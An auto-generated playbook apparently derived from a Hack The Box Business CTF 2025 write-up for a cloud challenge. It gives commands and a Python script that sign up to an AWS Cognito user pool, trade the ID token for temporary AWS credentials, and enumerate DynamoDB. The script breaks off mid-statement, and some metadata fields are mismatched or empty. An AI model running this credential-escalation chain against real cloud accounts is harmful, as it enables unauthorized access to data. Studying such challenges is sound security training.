# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-45011C643F56B188`
> Repository: hackthebox/business-ctf-2025
> Original path: cloud/EBS/README.md
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/cloud/EBS/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

Vault 4th 4 2025 Prepared By: busfactor Challenge Author: busfactor Difficulty: Medium Classification: Official

## Concept

Vault 4th 4 2025 Prepared By: busfactor Challenge Author: busfactor Difficulty: Medium Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Understanding of AWS Cognito
- Familiarity with AWS CLI
- Knowledge of IAM Roles and Permissions
- Basic web application enumeration (intercepting requests)
- Experience with DynamoDB

## Tools

python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
{
  "broadcastsApiUrl": "[CHALLENGE_BROADCASTS_API_URL]",
  "cognito": {
    "awsRegion": "[CHALLENGE_AWS_REGION]",
    "identityPoolId": "[CHALLENGE_COGNITO_IDENTITY_POOL_ID]",
    "oauthDomain": "[CHALLENGE_COGNITO_OAUTH_DOMAIN]",
    "userPoolClientId": "[CHALLENGE_COGNITO_USER_POOL_CLIENT_ID]",
    "userPoolId": "[CHALLENGE_COGNITO_USER_POOL_ID]"
  }
}

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
aws cognito-idp sign-up \
    --region [CHALLENGE_AWS_REGION] \
    --client-id [CHALLENGE_COGNITO_USER_POOL_CLIENT_ID] \
    --username 'testuser@example.com' \
    --password 'Password123!'
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
#!/usr/bin/env python3

import argparse
import subprocess
import json
import sys
import shlex

def run_aws_command(command_list):
    """Runs an AWS CLI command and returns the parsed JSON output."""
    try:
        # Using shlex.join for better visualization in error messages if needed
        print(
            f"Executing: aws {' '.join(shlex.quote(c) for c in command_list)}", file=sys.stderr)
        process = subprocess.run(['aws'] + command_list,
                                 capture_output=True,
                                 text=True,
                                 check=True,  # Raise CalledProcessError on non-zero exit
                                 encoding='utf-8')
        try:
            return json.loads(process.stdout)
        except json.JSONDecodeError as e:
            print(f"Error: Failed to decode JSON from AWS CLI output.",
                  file=sys.stderr)
            print(f"Output was:\n{process.stdout}", file=sys.stderr)
            raise e

    except subprocess.CalledProcessError as e:
        print(
            f"Error: AWS CLI command failed with exit code {e.returncode}", file=sys.stderr)
        print(
            f"Command: aws {' '.join(shlex.quote(c) for c in e.cmd)}", file=sys.stderr)
        print(f"Stderr:\n{e.stderr}", file=sys.stderr)
        print(f"Stdout:\n{e.stdout}", file=sys.stderr)
        raise e
    except FileNotFoundError:
        print("Error: 'aws' command not found. Is the AWS CLI installed and in your PATH?", file=sys.stderr)
        sys.exit(1)
    except Exception as e:
        print(f"An unexpected error occurred: {e}", file=sys.stderr)
        raise e

def main():
    parser = argparse.ArgumentParser(
        description="Exchange a Cognito ID Token for temporary AWS credentials.",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter
    )
    parser.add_argument("--id-token", required=True,
                        help="Cognito User Pool ID Token")
    parser.add_argument("--identity-pool-id", required=True,
                        help="Cognito Identity Pool ID (e.g., eu-north-1:xxxx)")
    parser.add_argument("--user-pool-id", required=True,
                        help="Cognito User Pool ID (e.g., eu-north-1_yyyy)")
    parser.add_argument("--region", required=True,
                        help="AWS Region (e.g., eu-north-1)")

    args = parser.parse_args()

    # Construct the provider name required for the --logins parameter
    provider_name = f"cognito-idp.{args.region}.amazonaws.com/{args.user_pool_id}"
    logins_map_entry = f"{provider_name}={args.id_token}"

    # 1. Get the Cognito Identity ID
    print("Step 1: Getting Cognito Identity ID...", file=sys.stderr)
    get_id_command = [
        'cognito-identity', 'get-id',
        '--identity-pool-id', args.identity_pool_id,
        '--logins', logins_map_entry,
        '--region', args.region
    ]
    try:
        get_id_response = run_aws_command(get_id_command)
        identity_id = get_id_response.get('IdentityId')
        if not identity_id:
            print("Error: Could not find 'IdentityId' in get-id response.",
                  file=sys.stderr)
            print(f"Response: {get_id_response}", file=sys.stderr)
            sys.exit(1)
        print(
            f"Successfully obtained Identity ID: {identity_id}", file=sys.stderr)

    except Exception:
        # Error details printed by run_aws_command
        sys.exit(1)

    # 2. Get Temporary AWS Credentials
    print("\nStep 2: Getting temporary AWS credentials...", file=sys.stderr)
    get_creds_command = [
        'cognito-identity', 'get-credentials-for-identity',
        '--identity-id', identity_id,
        '--logins', logins_map_entry,
        '--region', args.region
    ]
    try:
        get_creds_response = run_aws_command(get_creds_command)
        credentials = get_creds_response.get('Credentials')
        if not credentials or 'AccessKeyId' not in credentials or 'SecretKey' not in credentials or 'SessionToken' not in credentials:
            print("Error: Could not find 'Credentials' (or required keys) in get-credentials-for-identity response.", file=sys.stderr)
            print(f"Response: {get_creds_response}", file=sys.stderr)
            sys.exit(1)

        # expiration = credentials.get('Expiration', 'N/A')  # Unix timestamp
        print(f"Successfully obtained credentials.", file=sys.stderr)

        # 3. Output export commands
        print("\n# Run the following commands to set AWS environment variables:", file=sys.stderr)
        print(
            f"export AWS_ACCESS_KEY_ID='{shlex.quote(credentials['AccessKeyId'])}'")
        print(
            f"export AWS_SECRET_ACCESS_KEY='{shlex.quote(credentials['SecretKey'])}'")
        print(
            f"export AWS_SESSION_TOKEN='{shlex.quote(credentials['SessionToken'])}'")
        print(f"export AWS_REGION='{shlex.quote(args.region)}'")

    except Exception as e:
        # Error details printed by run_aws_command
        print(
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
python3 cognito_to_aws_creds.py \
    --id-token "[EXAMPLE_ID_TOKEN]" \
    --identity-pool-id "[CHALLENGE_COGNITO_IDENTITY_POOL_ID]" \
    --user-pool-id "[CHALLENGE_COGNITO_USER_POOL_ID]" \
    --region "[CHALLENGE_AWS_REGION]"
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
# Run the following commands to set AWS environment variables:
export AWS_ACCESS_KEY_ID=[GENERATED_AWS_ACCESS_KEY_ID]
export AWS_SECRET_ACCESS_KEY=[GENERATED_AWS_SECRET_ACCESS_KEY]
export AWS_SESSION_TOKEN=[GENERATED_AWS_SESSION_TOKEN]
export AWS_REGION=[CHALLENGE_AWS_REGION]

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
aws dynamodb list-tables --region [CHALLENGE_AWS_REGION]
```

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `cloud/EBS/README.md`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/cloud/EBS/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
